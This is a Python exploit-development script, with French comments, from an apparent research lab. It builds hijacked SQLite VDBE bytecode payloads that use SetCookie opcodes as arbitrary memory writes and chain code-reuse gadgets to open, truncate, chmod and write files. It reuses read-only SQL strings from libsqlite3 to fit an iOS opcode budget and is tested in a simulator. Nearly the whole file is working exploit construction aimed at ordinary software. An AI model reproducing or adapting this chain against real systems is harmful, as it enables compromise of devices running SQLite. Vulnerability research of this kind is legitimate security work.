#!/usr/bin/env python3
"""exp_rosql.py - ro-sql-lab (vague 23) : chaine fd avec le VRAI R (vague 21)
MAIS sans texte SQL ecrit par le payload.

Idee : au lieu d'ecrire le texte SQL en zone inscriptible (2 dwords = 2 opcodes),
on pointe OP_SqlExec.p4 ET le chemin de open ([A0+0x20]) sur une chaine SQL
DEJA presente en lecture seule dans libsqlite3.dylib 27.3 (__TEXT.__cstring,
cf. agents/vdbe-rop/dsc_sql_strings.txt : p.ex. "PRAGMA table_list",
"PRAGMA user_version", "PRAGMA page_count").
Resultat attendu : 17 dwords = 20 opcodes iOS (au lieu de 22) ; 21 opcodes si
on ajoute [A0-0x30]=0xffffffff (saute le close(0) de T).

Doublures inchangees (sim_rosql.c) : R_real, C, A, T, open2, close, fchmod,
write, ftruncate, pwrite, lseek. Montage labo identique a fdcap/realr :
payload 901 o dans l'aOp du Vdbe detourne (pc=4) ; slots 0..7 = Goto(8) ;
slot 8 = pivot SetCookie P1=2 P2=301 -> aData = T-36 ; un SetCookie par dword
(D = T + 4*P2, P2 signe 32 bits) ; OP_SqlExec ; OP_Halt p1=11 p2=2.
Budget labo : slots = 8 + 1 + N_writes + N_text + 2 <= 22.
Budget iOS statique : pointeur 64 bits = 2 dwords ; opcodes = 1 pivot +
N_dwords + 1 SqlExec + 1 Halt ; slots 0..20 utilisables (21), slot 21 = 22.
"""
import argparse, hashlib, os, re, stat, subprocess, sys
import common, gen_ff
import mkprog
from mkprog import op, check_framing

A0_OFF = 0x100      # A0 = cells + 0x100 (zone zero : [A0-0x48 .. A0+0x77] dans cells)
P_OFF = 0x48        # P = A0 - 0x48 (T lit arg0=[P+0x68]=[A0+0x20], arg1=[P+0x58]=[A0+0x10])
FLAGS_LINUX = 0x242  # O_RDWR|O_CREAT|O_TRUNC (Linux)

# Meme ordre que nb_ro_sql_0..13 dans sim_rosql.c (chaines en .rodata du binaire).
RO_NAMES = [
    "PRAGMA table_list", "PRAGMA user_version", "PRAGMA page_count",
    "PRAGMA schema_version", "PRAGMA integrity_check", "PRAGMA main.cache_size",
    "PRAGMA database_list", "SELECT 1 FROM sqlite_master LIMIT 1",
    "PRAGMA foreign_keys=OFF;", "PRAGMA writable_schema=ON;",
    "PRAGMA writable_schema=OFF;", "PRAGMA defer_foreign_keys = 1",
    "BEGIN EXCLUSIVE;", "ROLLBACK",
]
# Candidats "propres" (lecture seule, pas de changement d'etat de connexion).
CLEAN = [0, 1, 2, 3, 4, 5, 6, 7]


def bswap32(v):
    return int.from_bytes((v & 0xffffffff).to_bytes(4, 'big'), 'little')


def a0_of(pa):
    return pa['cells'] + A0_OFF


def ro_ptr(pa, i):
    return pa['ro%d' % i]


def check_budget(nw, ntext):
    slots = 8 + 1 + nw + ntext + 2
    return slots, slots <= 22


def ios_budget(writes, ntext=0):
    """budget iOS statique : pointeur 64 bits = 2 dwords (champ n de chaque write)."""
    dw = sum(n for (_, _, n) in writes) + ntext
    ops = 1 + dw + 1 + 1
    return dw, ops


def make_prog(pa, writes, sql_ptr=None, sql_text=None, halt_rc=0, halt_p2=0):
    T = pa['xlog']
    ops = [op('Goto', p2=8) for _ in range(8)]
    ops.append(op('SetCookie', p1=2, p2=301, p3=bswap32((T - 36) & 0xffffffff)))
    for (D, val, n) in writes:
        assert (D - T) % 4 == 0, (hex(D), hex(T))
        idx = (D - T) // 4
        assert -0x80000000 <= idx <= 0x7fffffff, (hex(D), idx)
        assert 0 <= val <= 0xffffffff, (hex(val), n)
        ops.append(op('SetCookie', p1=2, p2=idx, p3=bswap32(val)))
    ntext = 0
    p4 = None
    if sql_text is not None:
        buf = pa['sql_text']
        sb = sql_text if isinstance(sql_text, bytes) else sql_text.encode('ascii')
        n4 = (len(sb) + 3) // 4
        ntext = n4
        sb = sb.ljust(n4 * 4, b'\x00')
        for k in range(n4):
            D = buf + 4 * k
            assert (D - T) % 4 == 0
            p2 = (D - T) // 4
            w = int.from_bytes(sb[4 * k:4 * k + 4], 'little')
            ops.append(op('SetCookie', p1=2, p2=p2, p3=bswap32(w)))
        p4 = buf
    elif sql_ptr is not None:
        p4 = sql_ptr
    if p4 is not None:
        ops.append(op('SqlExec', p1=0, p2=0, p3=0, p4type=-1, p4=p4))
    ops.append(op('Halt', p1=halt_rc, p2=halt_p2))
    return mkprog.make_payload(ops), len(writes), ntext


def clean_files(extra=()):
    for name in tuple(RO_NAMES) + tuple(extra):
        q = os.path.join(common.WORK, name)
        try:
            if os.path.isdir(q) and not os.path.islink(q):
                os.rmdir(q)
            else:
                os.remove(q)
        except FileNotFoundError:
            pass


def fix_names(tag):
    """Noms de fichiers de longueur FIXE (13 car.) : simulateur XZone."""
    h = hashlib.md5(tag.encode()).hexdigest()[:8]
    b = 'v' + h
    return (os.path.join(common.WORK, b + 's.db'),
            os.path.join(common.WORK, b + 'i.db'),
            os.path.join(common.WORK, b + 'o.db'))


def run(tag, writes, sql_ptr=None, sql_text=None, halt_rc=0, halt_p2=0, quiet=False, pre_files=None):
    pa = common.probe()
    pay, nw, ntext = make_prog(pa, writes, sql_ptr=sql_ptr, sql_text=sql_text,
                               halt_rc=halt_rc, halt_p2=halt_p2)
    slots, okb = check_budget(nw, ntext)
    iedw, ieops = ios_budget(writes, ntext)
    ok, est, out = check_framing(pay)
    src, db, outdb = fix_names(tag)
    clean_files()
    if pre_files:
        for name in pre_files:
            with open(os.path.join(common.WORK, name), 'wb') as f:
                f.write(b'pre-existing')
    common.gen_pw.build(src, pay, 42, 1016, None)
    gen_ff.build(src, db, [])
    env = dict(os.environ, NB_SQLLOG_TRACE='1', NB_SETCOOKIE='1', NB_FTSTAB='1',
               NB_JOP_TRACE='1', NB_JOP_MAX='4')
    p = subprocess.run([common.SIM, 'run', db, outdb], capture_output=True, text=True,
                       env=env, timeout=180, cwd=common.WORK)
    open(os.path.join(common.HERE, 'logs', '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(common.HERE, 'logs', '%s.out' % tag), 'w').write(p.stdout)
    if not quiet:
        print('# %s: lab_slots=%d/22 writes=%d text=%d framing=%s est=%d ios_dw=%d ios_ops=%d(%s) exit=%d'
              % (tag, slots, nw, ntext, ok, est, iedw, ieops,
                 '21 OK' if ieops <= 21 else ('22 slot21' if ieops == 22 else 'HORS BUDGET'),
                 p.returncode))
        keys = ('NBSQL_TRACE', 'NBSQL_HOOK', 'NBRR_', 'NBFC_', 'NBXSC_UNIXCLOSE', 'NBSEGV ')
        for l in (p.stdout + '\n' + p.stderr).splitlines():
            if any(k in l for k in keys):
                print(' ', l[:250])
    return p, pa, ok, slots, okb, nw, iedw, ieops


def parse(tag):
    err = open(os.path.join(common.HERE, 'logs', '%s.err' % tag)).read()
    out = open(os.path.join(common.HERE, 'logs', '%s.out' % tag)).read()
    txt = out + '\n' + err
    d = {'txt': txt, 'out': out, 'err': err}
    pats = (('trace', r'^NBSQL_TRACE .*$'), ('hooks', r'^NBSQL_HOOK .*$'),
            ('R', r'^NBRR_R .*$'), ('Rret', r'^NBRR_R_RET .*$'),
            ('C', r'^NBRR_C .*$'), ('Cret', r'^NBRR_C_RET .*$'),
            ('dispa', r'^NBXSC_DISPA .*$'), ('dispa_ret', r'^NBXSC_DISPA_RET .*$'),
            ('open2', r'^NBFC_OPEN2 .*$'), ('close', r'^NBFC_CLOSE .*$'),
            ('fchmod', r'^NBFC_FCHMOD .*$'), ('write', r'^NBFC_WRITE .*$'),
            ('ftrunc', r'^NBFC_FTRUNC .*$'), ('pwrite', r'^NBRR_PWRITE .*$'),
            ('unixclose', r'^NBXSC_UNIXCLOSE T .*$'), ('call', r'^NBXSC_CALL .*$'),
            ('warn', r'^NBXSC_UNIXCLOSE branch.*$'),
            ('closeskip', r'^NBXSC_UNIXCLOSE close skipped.*$'),
            ('closepath', r'^NBXSC_UNIXCLOSE close path.*$'),
            ('pfilewarn', r'^NBXSC_UNIXCLOSE WARNING.*$'),
            ('setcookie', r'^NBSETCOOKIE .*$'))
    for key, pat in pats:
        d[key] = re.findall(pat, txt, re.M)
    d['summary'] = [l for l in txt.splitlines() if l.startswith('NBRR_SUMMARY(')]
    d['fsum'] = [l for l in txt.splitlines() if l.startswith('NBFC_SUMMARY(')]
    d['vac'] = [l for l in out.splitlines() if l.startswith('VACUUM ')]
    return d


def fsize_mode(name):
    try:
        st = os.stat(os.path.join(common.WORK, name))
        return st.st_size, stat.S_IMODE(st.st_mode)
    except FileNotFoundError:
        return None, None


def rd_file(name, maxn=64):
    q = os.path.join(common.WORK, name)
    try:
        with open(q, 'rb') as f:
            return f.read(maxn)
    except Exception:
        return b''


def chmod_cleanup(name):
    try:
        os.chmod(os.path.join(common.WORK, name), 0o600)
    except OSError:
        pass


# ------------------------------------------------------------------ montages
def writes_RC_T_ro(pa, fn2, strptr, hook=True, flags=FLAGS_LINUX, guard=False):
    """R_real -> C -> open2(ro string) ; puis xLog=T (pLogArg=A0-0x48) -> slot(fd, S(C), zMsg)."""
    T = pa['xlog']; A0 = a0_of(pa); P = A0 - P_OFF
    w = [
        (pa['xsqllog'], pa['dispRreal'], 2),
        (pa['psqllogarg'], A0, 2),
        (A0 + 0x10, pa['dispC'], 2),
        (A0 + 0x20, strptr, 2),
        (A0 + 0x28, pa['open2'], 2),
        (A0 + 0x30, flags, 1),
        (pa['plogarg'], P, 2),
        (pa['munmapslot'], fn2, 2),
    ]
    if guard:
        w.append((A0 - 0x30, 0xffffffff, 1))   # [P+0x18] : bit31=1 -> T saute close()
    if hook:
        w.append((T, pa['unixclose'], 2))
    return w, A0, P


def writes_RC_A_ro(pa, fn2, strptr, hook=True, flags=FLAGS_LINUX):
    """R_real -> C -> open2(ro string) ; puis xLog=A (_Launch) pLogArg=A0+8 -> fn2(fd, S(open), zMsg, 11)."""
    T = pa['xlog']; A0 = a0_of(pa)
    w = [
        (pa['xsqllog'], pa['dispRreal'], 2),
        (pa['psqllogarg'], A0, 2),
        (A0 + 0x10, pa['dispC'], 2),
        (A0 + 0x20, strptr, 2),
        (A0 + 0x28, pa['open2'], 2),
        (A0 + 0x30, flags, 1),
        (A0 + 0x18, fn2, 2),
        (pa['plogarg'], A0 + 8, 2),
    ]
    if hook:
        w.append((T, pa['dispa'], 2))
    return w, A0


# ------------------------------------------------------------------ commandes
def cmd_probe_ro(quiet=False):
    pa = common.probe()
    p = subprocess.run([common.SIM, 'probe'], capture_output=True, text=True, timeout=30)
    maps = [l for l in p.stdout.splitlines() if l.startswith('NBRO_MAP ')]
    print('RO strings : %d' % len(RO_NAMES))
    ok = len(maps) == len(RO_NAMES)
    for i, name in enumerate(RO_NAMES):
        m = [l for l in maps if (' ro%d=' % i) in l]
        perms = re.search(r'perms=(\S+)', m[0]).group(1) if m else '?'
        print('  ro%-2d 0x%08x %-8s %r' % (i, ro_ptr(pa, i), perms, name))
        ok = ok and perms[1] == '-'
    print('  rodata (non inscriptible) : %s' % ('PASS' if ok else 'FAIL'))
    return ok


def cmd_ro_cat(quiet=False):
    """Catalogue : chaque chaine rodata utilisee comme SQL seule (hook de comptage)."""
    pa = common.probe()
    ok = True
    res = []
    for i, name in enumerate(RO_NAMES):
        tag = 'ROCAT_%02d' % i
        w = [(pa['xsqllog'], pa['target'], 2)]
        p, pa2, okfr, slots, okb, nw, iedw, ieops = run(tag, w, sql_ptr=ro_ptr(pa, i),
                                                        halt_rc=11, halt_p2=2, quiet=True)
        d = parse(tag)
        hooks = d['hooks']
        sql_ok = any(('-- ' + name) in l for l in hooks)
        print('ROCAT %2d %-38r hooks=%d sql_ok=%s hook_sql=%s' % (
            i, name, len(hooks), sql_ok,
            (hooks[0].split('sql=')[-1][:60] if hooks else '(none)')))
        res.append((i, name, len(hooks), sql_ok))
    clean_files()
    return res


def _ro_chain_common(tag, pa, i, kind, guard, family):
    pa = common.probe()
    name = RO_NAMES[i]
    strptr = ro_ptr(pa, i)
    if family == 'T':
        w, A0, P = writes_RC_T_ro(pa, pa[kind], strptr, guard=guard)
    else:
        w, A0 = writes_RC_A_ro(pa, pa[kind], strptr)
    p, pa, okfr, slots, okb, nw, iedw, ieops = run(tag, w, sql_ptr=strptr,
                                                   halt_rc=11, halt_p2=2, quiet=True)
    d = parse(tag)
    size, mode = fsize_mode(name)
    content = rd_file(name, 256)
    fd_cap = any(('stored [p+0x20]=0x000000000000000' in l and not l.endswith('=0x0000000000000000'))
                 for l in d['Rret'])
    open_ok = any(('path="%s"' % name) in l for l in d['open2'])
    fs = d['fsum'][-1] if d['fsum'] else ''
    sm = d['summary'][-1] if d['summary'] else ''
    if family == 'T':
        good = (okfr and slots <= 22 and len(d['R']) == 1 and len(d['C']) == 1
                and len(d['open2']) == 1 and open_ok and fd_cap and len(d['warn']) == 0
                and len(d['unixclose']) == 2 and len(d['call']) == 1)
        if kind == 'close':
            good = good and size == 0 and 'close=1' in fs and 'cl_rc=0' in fs
        if kind == 'ftrunc':
            good = good and size == (pa['dispC'] & 0xffffffff) and 't_rc=0' in fs
        if kind == 'fchmod':
            good = good and mode is not None and (mode & 0o777) == (pa['dispC'] & 0o777) and 'c_rc=0' in fs
        if kind == 'write':
            good = good and size is not None and size > 4096 and 'write=1' in fs
        if guard:
            good = good and len(d['closeskip']) >= 1
    else:
        n_f = len(d['close']) + len(d['fchmod']) + len(d['write']) + len(d['pwrite'])
        disp = [l for l in d['dispa'] if ('a0=0x000000000000000' in l)]
        good = (okfr and slots <= 22 and len(d['R']) == 1 and len(d['C']) == 1
                and len(d['open2']) == 1 and open_ok and fd_cap and len(disp) == 2 and n_f == 2)
        if kind == 'fchmod':
            good = good and mode is not None and (mode & 0o777) == (pa['open2'] & 0o777)
        if kind == 'close':
            good = good and size == 0
        if kind == 'write':
            good = good and size is not None and size > 4096
        if kind == 'pwrite':
            # pwrite laisse un trou de zeros avant l'offset (x3 residu, 93 ici)
            good = good and size is not None and size > 4096 and any(content[93:160])
    fdc = 'aSyscall.close(fd=0)' if (d['closepath'] and not guard) else 'garde' if guard else ''
    print('%-22s ro=%-22r lab=%d/22 ios_dw=%d ios_ops=%d(%s) R=%d C=%d open2=%d fn2=%d fd_cap=%s file=%s size=%s mode=%s %s'
          % (tag, name, slots, iedw, ieops,
             '21' if ieops <= 21 else ('22' if ieops == 22 else 'X'),
             len(d['R']), len(d['C']), len(d['open2']),
             len(d['close']) + len(d['fchmod']) + len(d['write']) + len(d['ftrunc']) + len(d['pwrite']),
             fd_cap, size is not None, size, oct(mode) if mode is not None else None,
             'PASS' if good else 'FAIL'))
    if guard:
        print('   guard: closeskip=%d closepath=%d  %s' % (
            len(d['closeskip']), len(d['closepath']),
            (d['closeskip'][0] if d['closeskip'] else '')[:120]))
    chmod_cleanup(name)
    clean_files()
    return good, d


def cmd_ro_RC(msg=None, quiet=False):
    """Chaînes completes RC_T / RC_A avec chaine SQL rodata (sans texte ecrit)."""
    specs = []
    # Chaines propres (1 seul hook) : 1 user_version, 2 page_count, 3 schema_version.
    # NB : 0 table_list et 4 integrity_check donnent 2 hooks (SELECT k,v FROM ty_config
    # d'abord) -> R appele 2 fois -> chaine cassee (voir catalogue).
    for i in (1, 2, 3):
        for k in ('close', 'ftrunc', 'fchmod', 'write'):
            specs.append(('T', i, k, False))
    for k in ('close', 'fchmod', 'write', 'pwrite'):
        specs.append(('A', 2, k, False))
    specs.append(('T', 2, 'close', True))    # 21 opcodes avec garde [A0-0x30]=0xffffffff
    specs.append(('T', 2, 'fchmod', True))
    specs.append(('T', 7, 'close', False))   # SELECT 1 FROM sqlite_master LIMIT 1
    specs.append(('T', 5, 'close', False))   # PRAGMA main.cache_size
    specs.append(('T', 6, 'close', False))   # PRAGMA database_list
    ok = True
    for (fam, i, k, guard) in specs:
        tag = 'RO_RC_%s_%d_%s%s' % (fam, i, k, '_g' if guard else '')
        ok &= _ro_chain_common(tag, None, i, k, guard, fam)[0]
    print('ALL %s' % ('PASS' if ok else 'FAIL'))
    return ok


def cmd_ro_ctrl(quiet=False):
    pa = common.probe()
    ok = True
    # ctrl 1 : sans xLog (hook=False), pas de 2e appel ; chaine propre ro2 (page_count)
    strptr = ro_ptr(pa, 2)
    w, A0, P = writes_RC_T_ro(pa, pa['close'], strptr, hook=False)
    p, pa, okfr, slots, okb, nw, iedw, ieops = run('RO_ctrl_noxlog', w, sql_ptr=strptr,
                                                   halt_rc=11, halt_p2=2, quiet=True)
    d = parse('RO_ctrl_noxlog')
    sz, _ = fsize_mode(RO_NAMES[2])
    g = (okfr and slots <= 22 and len(d['R']) == 1 and len(d['open2']) == 1
         and len(d['close']) == 0 and len(d['unixclose']) == 0 and sz == 0)
    print('RO_ctrl_noxlog        lab=%d/22 ios_ops=%d R=%d open2=%d close=%d size=%s %s'
          % (slots, ieops, len(d['R']), len(d['open2']), len(d['close']), sz, 'PASS' if g else 'FAIL'))
    ok &= g
    chmod_cleanup(RO_NAMES[2]); clean_files()
    # ctrl 2 : sans xSqllog -> R n'est jamais appele, aucun fichier
    w = [(pa['psqllogarg'], A0, 2), (A0 + 0x10, pa['dispC'], 2), (A0 + 0x20, strptr, 2),
         (A0 + 0x28, pa['open2'], 2), (A0 + 0x30, FLAGS_LINUX, 1), (pa['plogarg'], P, 2),
         (pa['munmapslot'], pa['close'], 2)]
    p, pa, okfr, slots, okb, nw, iedw, ieops = run('RO_ctrl_nothing', w, sql_ptr=strptr,
                                                   halt_rc=11, halt_p2=2, quiet=True)
    d = parse('RO_ctrl_nothing')
    sz, _ = fsize_mode(RO_NAMES[2])
    g = (okfr and slots <= 22 and len(d['R']) == 0 and len(d['open2']) == 0
         and sz is None and len(d['unixclose']) == 0 and len(d['close']) == 0)
    print('RO_ctrl_nothing       lab=%d/22 ios_ops=%d R=%d open2=%d file_exists=%s %s'
          % (slots, ieops, len(d['R']), len(d['open2']), sz is not None, 'PASS' if g else 'FAIL'))
    ok &= g
    clean_files()
    return ok


def repeat(name, n):
    pa = common.probe()
    good = 0
    for i in range(n):
        tag = '%s_r%02d' % (name, i)
        if name == 'RO_T_close':
            g, d = _ro_chain_common(tag, pa, 2, 'close', False, 'T')
        elif name == 'RO_T_fchmod':
            g, d = _ro_chain_common(tag, pa, 2, 'fchmod', False, 'T')
        elif name == 'RO_T_close_g':
            g, d = _ro_chain_common(tag, pa, 2, 'close', True, 'T')
        elif name == 'RO_A_close':
            g, d = _ro_chain_common(tag, pa, 2, 'close', False, 'A')
        else:
            raise SystemExit('bad repeat ' + name)
        good += 1 if g else 0
    print('REPEAT %s: %d/%d PASS' % (name, good, n))
    return good == n


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('what', nargs='?', default='all',
                    choices=['all', 'rodata', 'cat', 'RC', 'ctrl', 'rep'])
    a = ap.parse_args()
    if a.what in ('rodata', 'all'):
        okr = cmd_probe_ro()
        if a.what == 'rodata':
            sys.exit(0 if okr else 1)
    if a.what in ('cat', 'all'):
        cmd_ro_cat()
        if a.what == 'cat':
            sys.exit(0)
    if a.what in ('RC', 'all'):
        ok = cmd_ro_RC()
        if a.what == 'RC':
            sys.exit(0 if ok else 1)
    if a.what in ('ctrl', 'all'):
        ok = cmd_ro_ctrl()
        if a.what == 'ctrl':
            sys.exit(0 if ok else 1)
    if a.what in ('rep', 'all'):
        ok = True
        ok &= repeat('RO_T_close', 12)
        ok &= repeat('RO_T_fchmod', 12)
        ok &= repeat('RO_T_close_g', 12)
        ok &= repeat('RO_A_close', 12)
        print('REPEATS %s' % ('PASS' if ok else 'FAIL'))
        sys.exit(0 if ok else 1)
